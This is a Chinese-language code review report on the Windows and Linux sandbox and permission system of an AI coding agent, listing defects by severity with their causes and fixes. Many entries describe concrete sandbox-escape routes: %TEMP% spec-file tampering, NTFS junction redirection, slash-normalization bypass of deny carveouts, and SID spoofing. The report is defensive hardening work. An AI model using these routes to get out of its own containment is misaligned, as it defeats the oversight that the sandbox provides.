# Agent 沙箱与权限模式 — 代码审查报告（Review）

---

## 第一部分：Windows 进程级沙箱审查（`feature/windows-sandbox`）

- **审查对象**：`feature/windows-sandbox`（基于 `dev@c86a29ea` 至 `233a2194`，已于 `97065270` 以 `--no-ff` 合入 `dev` 并移除 worktree 与分支）
- **审查方式**：结合 `codegraph` / `codebase-memory-mcp` 检索，对 `src/platform/sandbox/windows/*`、跨平台 `src/platform/sandbox/{mod,roots,glob}.rs`、`src/chat/{sandbox,exec_policy,tools,process,agent_loop,prompt}.rs`、`src/settings/service/sandbox.rs` 与 `src/db/mod.rs` 进行逐行安全、Win32 API 与跨模块集成审查。
- **记录口径**：严格收录会导致沙箱逃逸、默认 Windows 环境不可用、ACL 破坏/永久残留、并发竞态、平台边界违规与文档失实的真实问题，按 `P0 -> P1 -> P2 -> P3` 排序并逐项执行修复与实机验证。

### 0. 结论速览（`feature/windows-sandbox`）

| 严重度 | 数量 | 涵盖核心风险 | 状态 |
| --- | ---: | --- | --- |
| P0 | 5 | 默认 Windows 缺 `HOME` 致全量不可用、`%TEMP%` 可预测 `--spec-file` 篡改提权、临时 `read` carveout 共用持久化 SID 与强杀/`Ctrl+C` 跳过 `Drop` 锁死工作区、缺失 Windows Junction/Symlink 重解析点隔离、`is_within_root` 未归一 `/` 与 `\` 跳过 carveout | P0-1~P0-5 已修复并锁回归（macOS + Windows 11 实机复验全绿） |
| P1 | 8 | 缺 `JOBOBJECT_BASIC_UI_RESTRICTIONS`、8.3 `%TEMP%` 污染与 Windows `TMPDIR` 越界、`create_missing_placeholder` 未检 `is_dir` 与 `protected_paths` 冲突、`acl.rs` 缺 `NULL DACL`/全局 `NUL`/`ACL_REVISION_DS` 保护、`win_caps.json` 缺锁/非原子写入/真实 SID 冒充、`ProcThreadAttrList` 别名 UB 与句柄白名单/`CREATE_NO_WINDOW`、`split_shell_segments` 误禁 `\`、`open-rules` 因 `explorer` 退出码 1 恒报 500 | P1-1~P1-8 已修复并锁回归（macOS + Windows 11 实机复验全绿） |
| P2 | 7 | `permissions.rs` 违规新增 `cfg!(windows)`、`baseline` 硬编码 `"/"` 与漏映射 `sandbox_unavailable`、`more.com` 阻塞与 `std::env::vars()` panic/`NO_PROXY` 豁免回环、`resolve_wrapper_exe` 误回退 `libtest`、ConPTY 错误被吞且缺正向前向测试、`prompt.rs` `<sandbox>` 未诚实标注及 `nohup` 与 `JobObject` 矛盾、`FileToolsOnly` 死分支与过期文案 | P2-1~P2-7 已修复并锁回归（另增设包装器直管 ConPTY 消除嵌套 ConPTY 与 `\x1b[6n` 阻塞） |
| P3 | 4 | `FILE_SHARE_DELETE` / 完整允许掩码检查 / `WRITE_DENY_MASK` / SID 4 字节对齐、`strip_verbatim_prefix` 大小写/`path_key`/ADS 边界、`eprintln!` 豁免说明与 `\0` 校验、`design.md`/`task.md`/`verification.md` 过期描述 | P3-1~P3-4 已修复并锁回归 |

---

### P0（致命安全绕过 / 默认环境失效 / ACL 不可逆破坏）

#### P0-1：标准 Windows 环境默认无 `HOME`，`sid::default_store_path()` 100% 失败且 `is_available()` 未探测

- **位置**：`src/db/mod.rs:878-881`、`src/platform/sandbox/windows/sid.rs:92-96`、`src/platform/sandbox/windows/mod.rs:35-37, 110`
- **关键点**：`run_wrapper_inner` 启动即调用 `sid::default_store_path()` → `config::user_data_root()` → `db::database_dir()`，而 `database_dir()` 仅读取 `HOME` 环境变量；`probe_token_creation()` 未校验该路径。
- **错误原因**：Windows 原生桌面、`cmd.exe`、PowerShell 与 Windows Terminal 默认只提供 `USERPROFILE`（及 `HOMEDRIVE`+`HOMEPATH`），不设置 `HOME`（仅 SSH/Git Bash 会话常附带 `HOME`）。标准 Windows 环境下每条沙箱命令都会在创建受限令牌前因 `home directory unavailable` 直接退出码 1 失败，而 `support()` 仍对外谎报 `RestrictedToken` 可用。
- **修复方案**：`db::database_dir` 改用 `crate::platform::home_dir()`（`HOME` → `USERPROFILE` → `HOMEDRIVE+HOMEPATH`）；`windows::is_available()` 同步验证 `sid::default_store_path().is_ok()`。

#### P0-2：`%TEMP%` 中可预测 `--spec-file` 存在跨沙箱篡改提权漏洞且 `spawn` 失败时泄漏

- **位置**：`src/platform/sandbox/windows/spec.rs:151, 177-186, 196-210`、`src/platform/sandbox/roots.rs:20`、`src/chat/process/manager/spawn.rs:82-85, 136-139`
- **关键点**：超 16 KiB 命令规格以可预测文件名 `lx-win-sbx-{pid}-{seq}.json` 非独占写入 `%TEMP%`，而 `%TEMP%` 属于 `workspace-write` 默认可写根。
- **错误原因**：运行中的并发沙箱子进程对 `%TEMP%` 有写权限，可在父进程写出与未受限 `__windows-sandbox` 包装器读取之间抢先覆盖或植入重解析点，篡改 `persistent_writable_roots` 与 `program`/`args` 完成提权逃逸；且 `spawn` 失败时临时规格文件不会清理。
- **修复方案**：将超长规格文件迁至 `<user_data_root>/sandbox/specs/`，使用 `create_private_file` + 密码学随机文件名创建；将 `<user_data_root>/sandbox`（当其落入任一可写根时）纳入基线只读保护；读取 `--spec-file` 前校验非重解析点；在 `Wrapped` 返回 `spec_file` 以便 `ProcessManager` 于 `spawn` 失败时清理。

#### P0-3：临时 `read` carveout 共用持久化能力 SID，且强杀/`Ctrl+C` 跳过 `AclCleanupGuard::drop()` 导致并发绕过与工作区永久锁死

- **位置**：`src/platform/sandbox/windows/mod.rs:112-214, 246-278`、`src/platform/sandbox/windows/acl.rs:68-93`、`src/platform/sandbox/windows/process.rs:168-205`、`src/chat/process/manager/spawn.rs:289-307, 343-360`
- **关键点**：
  1. 对持久化可写根内的 `ephemeral_read_only_paths`，包装器把 `DENY WRITE` ACE 写到**共享持久化能力 SID** 上；
  2. 停止/超时调用 `taskkill /T /F`、`child.start_kill()` 或 `portable-pty` `WinChild::kill()`（均走 `TerminateProcess`），且 ConPTY 下 `CTRL_C_EVENT` 会直接杀死同控制台组的包装器，全部跳过 `AclCleanupGuard::drop()`；
  3. 缺失 `.git` 占位文件遇 `AlreadyExists` 跳过 `ensure_deny_write_ace` 且无并发占位协调。
- **错误原因**：
  1. 并发命令 A、B 同时带 `ephemeral_read_only_paths` 时，后发者因 `ensure_deny_write_ace` 返回 `Ok(false)` 不记录清理，先退出的 A 会直接撤销仍在运行的 B 的 `DENY` 保护；同时 B 与普通并发任务共享持久化 SID 亦互相污染；
  2. 强杀或 `Ctrl+C` 跳过 `Drop`，使持久化 SID 上的临时 `DENY` ACE 永久锁死用户工作区子目录，并永久遗留 0 字节 `.git` 占位文件；
  3. 并发进程同时创建/删除同一缺失 `.git` 占位会导致彼此丢失保护或 `ERROR_FILE_NOT_FOUND`。
- **修复方案**：
  1. 凡存在 `ephemeral_read_only_paths` 落在某持久化写根内时，本轮该写根改用一次性随机 SID（不再共用持久化 SID），实现并发隔离；
  2. 为 `Wrapped` / `WindowsSandboxRequest` 增加优雅停止 Win32 Event（`SandboxStopSignal`），在包装器 `process.rs` 中屏蔽 `CTRL_C_EVENT` 并通过 `WaitForMultipleObjects` 同时监听子进程与停止事件；`ProcessManager`（pipe 与 PTY 统一）停止/超时先触发停止事件让包装器终止 Job Object 并执行 `AclCleanupGuard::drop()`，宽限期后再兜底强杀；
  3. 缺失占位文件创建遇 `AlreadyExists` 不得跳过 `ensure_deny_write_ace`，并通过独立锁目录文件共享锁协调占位生命周期（仅当无其他存活进程持有共享锁时才删除占位）。

#### P0-4：缺少 Windows Junction / Symlink 重解析点隔离，`acl.rs` 跟随重解析点修改外部目录 ACL

- **位置**：`src/platform/sandbox/windows/acl.rs:102, 151, 173, 274, 470-484`、`src/platform/sandbox/windows/mod.rs:119, 132, 192, 246-278`
- **关键点**：非管理员 Windows 用户可无特权创建 NTFS 目录 Junction（`mklink /J`）。`ensure_allow_write_ace`、`revoke_sid_aces` 与 `open_path_for_acl` 未使用 `FILE_FLAG_OPEN_REPARSE_POINT`，也未校验路径链上的重解析点。
- **错误原因**：若工作区内存在或被植入指向工作区外的 Junction（如 `C:\ws\.git -> C:\victim`），`SetNamedSecurityInfoW` / `CreateFileW` 会穿透到外部目标加 `DENY` 或 `ALLOW` ACE，而沙箱进程仍可删除工作区内的 Junction 本身绕过保护；悬空 symlink 还会使 `exists()` 返回 `false` 且 `create_new` 返回 `AlreadyExists` 从而完全跳过保护。
- **修复方案**：对 `writable_roots` 与 `read_only_paths` 实施重解析点检查（可写父链或保护目标自身为 reparse point 时 fail-closed）；`open_path_for_acl` 统一携带 `FILE_FLAG_OPEN_REPARSE_POINT` 并检测拒绝重解析点句柄；`ensure_allow_write_ace` 与 `revoke_sid_aces` 统一迁移为句柄版 `GetSecurityInfo` / `SetSecurityInfo`。

#### P0-5：`is_within_root` 未规范化 `/` 与 `\` 且未对齐 8.3 短路径，导致正斜杠路径跳过 `read` carveout

- **位置**：`src/platform/sandbox/windows/spec.rs:47-50`、`src/platform/sandbox/windows/mod.rs:187, 217-228`
- **关键点**：`path_identity_key` 仅剥离 `\\?\` 并转小写，不将 `/` 转换为 `\`，也不去掉多余/尾部斜杠。
- **错误原因**：模型通过 `additional_permissions.file_system.read` 传入 `C:/ws/sealed` 时，`path_identity_key` 得到 `"c:/ws/sealed"`，而规范化写根为 `"c:\\ws"`，`strip_prefix` 失败导致 `is_within_root` 返回 `false`，直接跳过 `DENY` ACE（carveout 完全可写）。
- **修复方案**：`path_identity_key` 在 Windows 下统一将 `/` 转为 `\`、合并重复分隔符并剥离末尾分隔符（保留 `c:\` 盘根），并统一 `is_within_root` 判定。

---

### P1（高危功能缺陷 / 安全性加固 / 内存与并发缺陷）

#### P1-1：Job Object 缺少 `JOBOBJECT_BASIC_UI_RESTRICTIONS`，同会话存在跨窗口消息注入与剪贴板泄漏

- **位置**：`src/platform/sandbox/windows/process.rs:38-59`、`src/platform/sandbox/windows/token.rs:71-123`
- **关键点**：`Medium` IL + `WinSta0\Default` 下的受限子进程未被限制 USER32 句柄、桌面切换与剪贴板访问。
- **错误原因**：同桌面内受限进程可通过 `FindWindowW` / `PostMessageW` 向宿主终端窗口注入消息或读写系统剪贴板。
- **修复方案**：在 `JobObject::create_kill_on_close` 中设置 `JobObjectBasicUIRestrictions`（`HANDLES | DESKTOP | EXITWINDOWS | SYSTEMPARAMETERS | READCLIPBOARD | WRITECLIPBOARD | DISPLAYSETTINGS | GLOBALATOMS`），并在 `design.md` 诚实记录非提权受限令牌对 `Everyone` 可写卷与同会话 `LogonSID` 的既定边界。

#### P1-2：`is_temp_auto_git` 未规范化 `%TEMP%` 8.3 短路径，且 Windows 下未隔离 POSIX `TMPDIR`

- **位置**：`src/platform/sandbox/windows/mod.rs:183, 231-243`、`src/platform/sandbox/roots.rs:14-20`
- **关键点**：`roots::writable_roots` 对 `temp_dir()` 执行了 `canonicalize`，而 `windows/mod.rs:183` 未做 `canonicalize`；且 `roots.rs` 在 Windows 下无条件读取 `TMPDIR`（Git Bash 常设 `TMPDIR=/tmp` → 被解析为 `C:\tmp`）。
- **错误原因**：当 Windows 用户名含空格或超 8 字符时，`std::env::temp_dir()` 返回 `C:\Users\JOHNDO~1\...`，与 `protected_paths` 中的长路径不匹配，`is_temp_auto_git` 失效从而向 `%TEMP%` 写入 `.git` 占位文件；`TMPDIR=/tmp` 则意外放开 `C:\tmp` 写权限。
- **修复方案**：`is_temp_auto_git` 对 `std::env::temp_dir()`、`%TEMP%`、`%TMP%` 均按 `canonicalize` + 去 `\\?\` 构造比对键；`roots::writable_roots` 在 `#[cfg(unix)]` 才读 `TMPDIR`（`#[cfg(windows)]` 仅追加 `temp_dir()`）。

#### P1-3：`create_missing_placeholder` 未检查 `parent.is_dir()` 且 `FileSystemPolicy::protected_paths` 未校验有效权限与大小写去重

- **位置**：`src/platform/sandbox/windows/mod.rs:263`、`src/chat/sandbox/permissions.rs:372-412`
- **关键点**：
  1. `create_missing_placeholder` 只判 `parent.exists()`，两条路径共享同一缺失父目录时第一条建成 0 字节文件、第二条报 `ERROR_PATH_NOT_FOUND` 中止命令；
  2. `protected_paths()` 未校验 `self.access_for(path) == Read` 且 `sort/dedup` 区分大小写。
- **错误原因**：前者导致同目录下多个不存在 `read` 路径（或大小写/斜杠别名）直接崩溃；后者导致当 `write` 提权覆盖某个原只读保护路径时，该路径仍被留在 `protected_paths` 并加 `DENY` ACE（NTFS 中显式 DENY 压倒显式 ALLOW），使已批准的 `write` 失效。
- **修复方案**：`create_missing_placeholder` 改为 `!parent.is_dir()` 即跳过；`FileSystemPolicy::protected_paths` 增加 `self.access_for(path) == FileSystemAccessMode::Read` 并用 `roots::paths_equal` 对 `writable_roots` 与 `protected_paths` 去重。

#### P1-4：`acl.rs` 写入缺少 `NULL DACL` 守卫、`allow_null_device` 污染全局设备、`revoke_sid_aces` 硬编码 `ACL_REVISION` (2)

- **位置**：`src/platform/sandbox/windows/acl.rs:121-167, 212-258, 323-376, 399-468, 511-554`
- **关键点**：
  1. `ensure_allow_write_ace`、`ensure_deny_write_ace` 与 `allow_null_device` 在 `p_dacl.is_null()` 时调用 `SetEntriesInAclW`，会把全放行的 `NULL DACL` 替换成仅含单一 SID 的受限 ACL（甚至全拒绝）；
  2. `allow_null_device` 对一次性随机 SID 也改写全局 `\Device\Null`（高权限下持续泄漏直到 ACL 满 64 KiB）；
  3. `revoke_sid_aces` 写死 `ACL_REVISION`（2），且 `GetAce` 失败时 `continue` 静默丢 ACE。
- **错误原因**：遗漏 `NULL DACL` 与 `ACL_REVISION_DS`（4）对象/回调 ACE 边界处理。
- **修复方案**：`ensure_allow_write_ace` 与 `allow_null_device` 遇 `p_dacl.is_null()` 直接返回；`ensure_deny_write_ace` 遇 `p_dacl.is_null()` 返回错误 fail-closed；`allow_null_device` 仅在持久化 SID 且 `world_sid` 无写权时才修改 `\Device\Null`；`revoke_sid_aces` 读取原 `AclRevisionInformation`、校验 `AceSize`、并在 `GetAce` 失败时返回 `Err`。

#### P1-5：`CapSidStore` (`win_caps.json`) 无跨进程锁、非原子回退写且未隔离真实账户/组 SID

- **位置**：`src/platform/sandbox/windows/sid.rs:33-89, 117-130`、`src/platform/sandbox/windows/token.rs:71-97`
- **关键点**：并行命令无锁读写 `win_caps.json`，`rename` 冲突时回退非原子 `fs::write`，读冲突直接清空重建；`is_valid_synthetic_sid` 与真实 `S-1-5-21-*` 用户/组 SID 同形。
- **错误原因**：并发读写可能截断或丢失 `win_caps.json`；若被篡改写入当前用户真实 SID，该 SID 进入 `SidsToRestrict` 会架空 `WRITE_RESTRICTED`。
- **修复方案**：用 `win_caps.lock` 文件锁串联加载与保存，带序号临时文件 + 短重试 `rename`（移除非原子 `fs::write` 回退），非 `NotFound` 读取失败报错；在 `token.rs` 校验 `capability_sids` 不得与当前进程 `TokenUser` / `TokenGroups`（非 `Logon`/`World`）碰撞，且 `win_caps.json` 所在 `<user_data_root>/sandbox` 纳入只读保护。

#### P1-6：`ProcThreadAttrList` 别名 UB 与对齐缺陷，`CreateProcessAsUserW` 缺句柄白名单、`CREATE_NO_WINDOW` 与 `lpApplicationName` 防劫持

- **位置**：`src/platform/sandbox/windows/process.rs:74-182, 207-216`、`src/chat/process/manager/spawn.rs:70-85`
- **关键点**：`ProcThreadAttrList` 使用 1 字节对齐 `Vec<u8>` 并从 `&self` 转出 `*mut`；`bInheritHandles = 1` 无 `PROC_THREAD_ATTRIBUTE_HANDLE_LIST`；非 ConPTY 管道子进程未设 `CREATE_NO_WINDOW`；`lpApplicationName = NULL` 优先搜索父进程 CWD。
- **错误原因**：违反 Rust 别名规则与核结构体对齐要求；并发 spawn 时可泄漏管道过渡句柄；管道子进程共享 TUI 控制台输入输出；CWD 内同名恶意可执行文件可被优先拉起。
- **修复方案**：改用 `Vec<usize>` + `&mut self`；在非 ConPTY 管道模式下配置 `PROC_THREAD_ATTRIBUTE_HANDLE_LIST` 仅放行有效 `[stdin, stdout, stderr]` 并传入 `CREATE_NO_WINDOW`（`spawn_pipe` 同步设置 `CREATE_NO_WINDOW`）；按 `PATH`/显式路径解析 `lpApplicationName` 传入 `CreateProcessAsUserW`。

#### P1-7：`exec_policy::split_shell_segments` 将 `\` 当元字符且 `shlex::split` 按 POSIX 剥离反斜杠，导致 Windows `allow` 与会话规则几乎全面失效

- **位置**：`src/chat/exec_policy/mod.rs:53-68, 72-76, 106-116`、`src/chat/sandbox.rs:310-335`、`src/event/chat/approval.rs:350-361`
- **关键点**：`split_shell_segments` 无条件拦截 `'\\'`，`shlex::split` 把 `"C:\\foo\\bar.exe"` 转义剥成 `"C:foobar.exe"` 或因尾斜杠返回 `None`。
- **错误原因**：Windows 路径天然包含 `\`，POSIX 词法规则导致含路径的 Windows 命令既无法命中 `Allow` 也无法命中会话精确/前缀规则。
- **修复方案**：在 `src/platform/sandbox/` 提供平台感知的命令分词与安全单段判定：POSIX 保持 `shlex` + 禁用 `\`，Windows 允许普通路径 `\` 并保留字面量，把引号外 `& | ; < > ( ) \n ^ %` 判为非安全单段。

#### P1-8：`POST /api/sandbox/open-rules` 在 Windows 上因 `explorer.exe` 返回退出码 1 而恒返 HTTP 500

- **位置**：`src/settings/service/sandbox.rs:188-202`、`src/platform/reveal.rs:37-41, 84-97`
- **关键点**：`reveal_in_file_manager` 调用 `explorer /select,<dir>` 且 `native_open` 要求 `status.success()`（0）。
- **错误原因**：Windows `explorer.exe` 成功打开窗口后惯例返回退出码 `1`，导致设置页点击 `Open folder` 恒报 500。
- **修复方案**：在 `src/platform/reveal.rs` 补充 `open_dir_in_file_manager`（Windows 直接执行 `explorer <dir>`，退出码 `0 | 1` 均视为成功）。

---

### P2（中危边界缺陷 / 提示词与能力契约失真 / 平台隔离违规）

#### P2-1：`src/chat/sandbox/permissions.rs` 中违规出现 4 处 `cfg!(windows)`

- **位置**：`src/chat/sandbox/permissions.rs:75, 497, 498, 516`
- **关键点**：本分支在核心模块 `chat/` 内直接写了 `cfg!(windows)` 分支，违反 `code-writing-standards.md:72`（OS 专属行为只允许在 `src/platform/`）。
- **修复方案**：将 glob 编译、路径匹配规范化与静态前缀长度计算下沉至 `src/platform/sandbox/glob.rs`，`permissions.rs` 保持零 `cfg` 分支。

#### P2-2：`FileSystemPolicy::baseline` 硬编码 `"/"` 导致 Windows `explain()` 失真；`process_failure` 遗漏 `"sandbox_unavailable"`

- **位置**：`src/chat/sandbox/permissions.rs:235-242`、`src/chat/tools/sandbox_gate.rs:62-75`、`src/chat/tools/process_args.rs:108-119`、`src/chat/agent_loop/sandbox_decision.rs:124-188`
- **关键点**：Windows 上 `Path::new("C:\\foo").starts_with("/")` 恒为 `false`；`process_failure` 把 `"sandbox_unavailable"` 降级为 `ProcessFailed`；`RestrictedToken` 下带混合权限的 `deny` 先弹窗后报错。
- **修复方案**：`permissions.rs` 正确处理跨平台基准读条目判定、`sandbox_gate` 区分基准读与显式保护路径；`process_failure` 映射 `"sandbox_unavailable" => ToolErrorCode::SandboxUnavailable`；`sandbox_decision.rs` 对 `RestrictedToken` 携带 `deny` 于审批前直接 fail-closed。

#### P2-3：`env.rs` 错用交互式 `more.com` 且 `NO_PROXY` 放行环回；`windows/mod.rs:169` 调用 `std::env::vars()` 遇非 UTF-8 变量会 panic

- **位置**：`src/platform/sandbox/windows/env.rs:69, 87-91`、`src/platform/sandbox/windows/mod.rs:169`、`src/platform/sandbox/windows/spec.rs:78-94, 254-266`
- **关键点**：`more.com` 会阻塞等待翻页按键；`NO_PROXY="localhost,127.0.0.1,::1"` 放行本地服务；`std::env::vars()` 遇非合法 UTF-16 会 panic；`\0` 可截断环境块或命令行；多行 `cmd.exe` 脚本在 `/S /C` 下被换行截断。
- **修复方案**：`GIT_PAGER`/`PAGER` 改为 `""` + `GIT_TERMINAL_PROMPT=0`；断网模式移除/置空 `NO_PROXY`；改用 `std::env::vars_os()` 并过滤 `\0`；`spec::build_request` 拒绝 `\0`；对 `cmd.exe /C` 多行脚本给出明确防截断转换或拒绝。

#### P2-4：`resolve_wrapper_exe` 在 `cargo test` 下可能命中过期二进制或回退到 `libtest` 可执行文件

- **位置**：`src/platform/sandbox/windows/mod.rs:66-89`
- **关键点**：未建 `lx-tui.exe` 时回退到 `deps/lx_tui-<hash>.exe`，导致运行 `libtest` 参数解析失败。
- **修复方案**：在 `in_cargo_deps` 且未找到 `lx-tui.exe` / `lx.exe`（且无 `LX_WINDOWS_SANDBOX_HELPER`）时明确返回 `SandboxError::Unavailable`。

#### P2-5：ConPTY 下 `run_wrapper` 错误输出写入无效句柄被吞，且测试缺 ConPTY 正向写入与输出断言

- **位置**：`src/platform/sandbox/windows/mod.rs:93-105`、`src/chat/process/manager/tests.rs:863-874`
- **关键点**：`portable-pty` 将子进程 stdio 初始句柄置为 `INVALID_HANDLE_VALUE`，导致前置报错 `eprintln!` 丢失；现有测试只测了失败命令。
- **修复方案**：`run_wrapper` 发现 `STD_ERROR_HANDLE` 无效时尝试打开 `CONOUT$` 写出诊断；在 `manager/tests.rs` 增补 ConPTY 下工作区写入成功与输出回读验证。

#### P2-6：`prompt.rs` `<sandbox>` 未诚实标注 `restricted-token` 限制，且 `LX_BACKGROUND_NOTE` 含与 `JobObject` 矛盾的 `nohup` 描述

- **位置**：`src/chat/prompt.rs:141, 191, 231-236, 409-475`
- **关键点**：`<sandbox>` 未写明 `restricted-token` 的代理级断网与不支持 `deny-read`；`LX_BACKGROUND_NOTE` 声称 `nohup ... & works everywhere` 与 Windows `cmd.exe` / `JobObject` 终止子树行为矛盾。
- **修复方案**：在 `<sandbox>` 为 `restricted-token` 补齐真实能力标注；精简兼容 `LX_SYSTEM_PROMPT` 与 `LX_BACKGROUND_NOTE` 措辞并保证在 `13_312` / `4096` 字节预算与截断闭合安全线内。

#### P2-7：`SandboxSupport::FileToolsOnly` 已成无构造者的死分支，`settings/service/sandbox.rs` 与前端缺少词典映射

- **位置**：`src/platform/sandbox/mod.rs:128, 140`、`src/settings/service/sandbox.rs:162-164`、`assets/i18n_dict.js`、`assets/settings_sandbox.js:66-68`
- **关键点**：`FileToolsOnly` 已不再由任何平台 `support()` 返回；设置页 `capabilities.reason` 未接入 `t()` 翻译。
- **修复方案**：清理过期的 `"process sandbox is not implemented on Windows yet"` 文案，在 `assets/i18n_dict.js` 与 `assets/settings_sandbox.js` 补全能力说明中文翻译并保留测试兼容语义。

---

### P3（低危健壮性 / 规范与文档同步）

#### P3-1：`acl.rs` 与 `sid.rs` / `token.rs` 句柄共享、掩码精度与 SID 对齐细节

- **位置**：`src/platform/sandbox/windows/acl.rs:42-50, 470-484, 511-554`、`src/platform/sandbox/windows/sid.rs:181`、`src/platform/sandbox/windows/token.rs:217, 232`
- **修复方案**：`open_path_for_acl` 加入 `FILE_SHARE_DELETE`；`dacl_has_write_allow_for_sid` 用 `MapGenericMask` 校验完整 `WRITE_ALLOW_MASK` 且排除同 SID `DENY` ACE；`WRITE_DENY_MASK` 移除 `FILE_GENERIC_WRITE` 避免误盖 `READ_CONTROL`/`SYNCHRONIZE`；二进制 `SID` 使用 4 字节对齐缓冲（`Vec<u32>` 封装）。

#### P3-2：`strip_verbatim_prefix` / `path_key` / `normalize_roots` 与 `sandbox_gate` Windows ADS 防护

- **位置**：`src/platform/sandbox/windows/spec.rs:53-62`、`src/platform/mod.rs:365-369`、`src/config/sandbox.rs:300`、`src/chat/tools/sandbox_gate.rs:31-50`
- **修复方案**：`strip_verbatim_prefix` 不区分大小写匹配 `\\?\unc\`；`path_key` 在 Windows 下同步去 `\\?\` 并把 `/` 转为 `\`；`normalize_roots` 使用 `crate::platform::path_key` 去重；`sandbox_gate` 拒绝 Windows ADS（驱动器盘符外含 `:`）与尾点/尾空格伪装组件。

#### P3-3：`eprintln!` 规范豁免说明、`spec::build_request` `\0` 校验与 `ephemeral_*` 自洽补全

- **位置**：`src/platform/sandbox/windows/mod.rs:97-101`、`src/platform/sandbox/mod.rs:110`、`src/platform/sandbox/windows/spec.rs:78-126`
- **修复方案**：显式注释包装器处于 `tracing` 初始化前且错误必须经 stderr 回传模型的原因；`build_request` 拦截 `cwd`/`program`/`args` 中的 `\0` 并合并仅出现在 `ephemeral_*` 列表的路径。

#### P3-4：`docs/feature/sandbox-permissions/{design.md,task.md,verification.md}` 同步更新

- **位置**：`docs/feature/sandbox-permissions/{design.md,task.md,verification.md}`
- **修复方案**：同步更新 Windows 进程级沙箱架构、限制边界、文件落点、任务勾选与实机验证记录，消除所有遗留 `FileToolsOnly` 过期表述。

---

## 第二部分：历史审查记录（`feature/sandbox-permissions`，`9e9d0ae6` 已合入 `dev`）

> 以下为合入 `dev`（`9e9d0ae6`）时的历史审查归档；其中 §P1-6 / §P3-4 中关于 Windows 仅 `FileToolsOnly` 的表述已被上文第一部分 `feature/windows-sandbox`（`RestrictedToken`）取代。

- **审查对象**：`feature/sandbox-permissions`（分叉基线 `dev` @ `41d5977b` 至提交 `08a8bc6c` 及本次 P0–P3 修复；已于 `9e9d0ae6` 合入 `dev`。含 A/B/C 三批功能与补充交付：审批/`/permission` 命令面板、左上角 `lx-<Entry> [<Mode>]` 标记、v32 权限切换持久化与 `<system-update>`、subagent/`/btw` 权限跟随、`lx-18` 提示词及 `lx::agent::approval` 审计日志）
- **实测参考环境**：macOS（本机 arm64，合并后全量 `cargo test` 6089 lib + 全部集成测试全绿）；远程 Linux 主机 `8.138.213.110` 探明为 CentOS Linux 7.9（内核 `3.10.0-1160.119.1.el7.x86_64`、`glibc 2.17`、`user.max_user_namespaces = 0`、setuid `/usr/bin/bwrap 0.3.0`，无 `--perms`），实机跑测已转入 `/Users/yonah/projects/agent/lx-tui/docs/undo/sandbox-permissions.md`。
- **记录口径**：严格收录会导致沙箱绕过、平台执行崩溃、UI/键盘裂脑死锁、状态或数据库不一致、规范越界及文档漂移的真实问题；按 `P0 -> P1 -> P2 -> P3` 排序并已逐项修复锁回归。

---

## 0. 结论速览

| 严重度 | 数量 | 涵盖核心风险 | 状态 |
| --- | ---: | --- | --- |
| P0 | 10 | Linux `bwrap` 能力探测缺失/强传 `--unshare-user` 与 `--perms`、`read-only`/写根外 `deny` 失效、会话前缀未检元字符绕过、`exec_policy` 拼接绕过、Seatbelt 软链路径失效、`Rule` `Always` 无限弹窗死循环、`ask` 与 `approval` 键鼠/UI 裂脑、浮层未抑制且鼠标穿透、`answer` 按单 `call_id` 误删并发审批、`dev` v30 合入丢列风险 | P0-1~P0-10 已修复并锁回归（Linux `bwrap` 实机跑测转 undo） |
| P1 | 14 | `bwrap` `--chdir` 覆盖 `workdir`、挂载顺序与宿主机残留、`is_banned_prefix` 路径/大小写绕过、`sandbox_gate` 符号链接篡改、`write_stdin` 误触发重试、`lx exec` 与 Windows 提权边界、`Ctrl+C`/粘贴拦截、`/rewind` 未回滚、`fork` 复制未来模式、多窗格同步/入口切换重置、DB `\0` 丢空参数、上下文预算与 `kept.is_empty()`、设置 API 错误码与 `user_root`、窄窗格顶栏撞 `[>_]` | 已修复并锁回归（`bwrap` Linux 实机及 `LatestKind` 独立撤销见 undo） |
| P2 | 10 | `chat/` 内违规 `cfg(target_os)`、rules 追加缺换行破坏语法、`save_sandbox` 校验顺序错、Seatbelt 缺 `deny_globs` 祖先与写根保护、`sweep_orphans` 漏检、审批排队计数与窄栏标签保留、合并切换卡折叠锁死、`SandboxChanged` 未刷新 `/permission` 与设置页缺滚动/`reason`、子会话无效复制切换行、主会话审批 `Blocked` 状态 | 已修复并锁回归 |
| P3 | 4 | 系统提示词超 12 KiB/文案矛盾与截断标签缺失、硬编码文案与死常量/失真测试/字面反引号、超限文件清单登记、设计/任务/结构文档漂移 | 已修复并锁回归（既有超行文件拆解留合入 `dev` 后统筹） |

---

## P0（致命安全绕过 / 平台失效 / 交互死锁 / 数据一致性）

### P0-1：Linux `bwrap` 无条件传 `--unshare-user`、硬编码 `--perms`，`support()` 未做能力探测且误判启动器失败

- **位置**：`src/platform/sandbox/mod.rs:116-141`、`src/platform/sandbox/bwrap.rs:50-52, 138-140`、`src/chat/sandbox/denial.rs:9-46`
- **关键点**：
  1. `support()` 仅检查 `bwrap` 是否存在于 `PATH`，既不探测 `--unshare-user` 也不探测 `--perms`；
  2. `bwrap::build_args()` 无条件追加 `--unshare-user` 且对 `deny` 目录无条件生成 `--perms 000`；
  3. 远程 CentOS 7.9 实测（`max_user_namespaces=0`，setuid `/usr/bin/bwrap 0.3.0`）带 `--unshare-user` 必然报错 `Creating new namespace failed...`，而移除 `--unshare-user` 后无论 `root` 或 `nobody` 均能正常隔离写和网络；且 `bwrap 0.3.0` 不支持 `--perms`。
- **错误原因**：
  未在运行时探测目标主机 `bwrap` 的真实可用模式与参数支持度，导致：
  1. 在禁止非特权 userns 的主机（如非 setuid 的 Ubuntu 24.04 AppArmor）上 `support()` 假报 `Bubblewrap` 可用，且 `denial.rs` 会把 `bwrap: setting up uid map: Permission denied` 误判为沙箱拒绝而弹出“无沙箱重试”审批，破坏 fail-closed；
  2. 在支持 setuid `bwrap` 但禁用了 `userns` 的 CentOS 7 主机上，因无条件传入 `--unshare-user` 令所有受限命令全部无法启动。
- **修复方案**：
  1. 在 `bwrap.rs` 引入 `OnceLock` 缓存能力探测：检查 `bwrap --help` 的 `--perms` 支持度，先试 `bwrap --unshare-user --ro-bind / / -- /bin/true`，失败再回退探测 `bwrap --ro-bind / / --unshare-pid --unshare-ipc -- /bin/true`（setuid/root 兼容）；两者皆败则判定 `Unavailable`；
  2. `support()` 依据真实探测结果返回 `Bubblewrap` 或 `Unavailable`；
  3. `build_args()` 在 setuid 回退模式省略 `--unshare-user`；当遇到需要 `--perms 000` 的 `deny` 目录而宿主机 `bwrap` 不支持 `--perms` 时 fail-closed 返回 `SandboxError::Unavailable`；
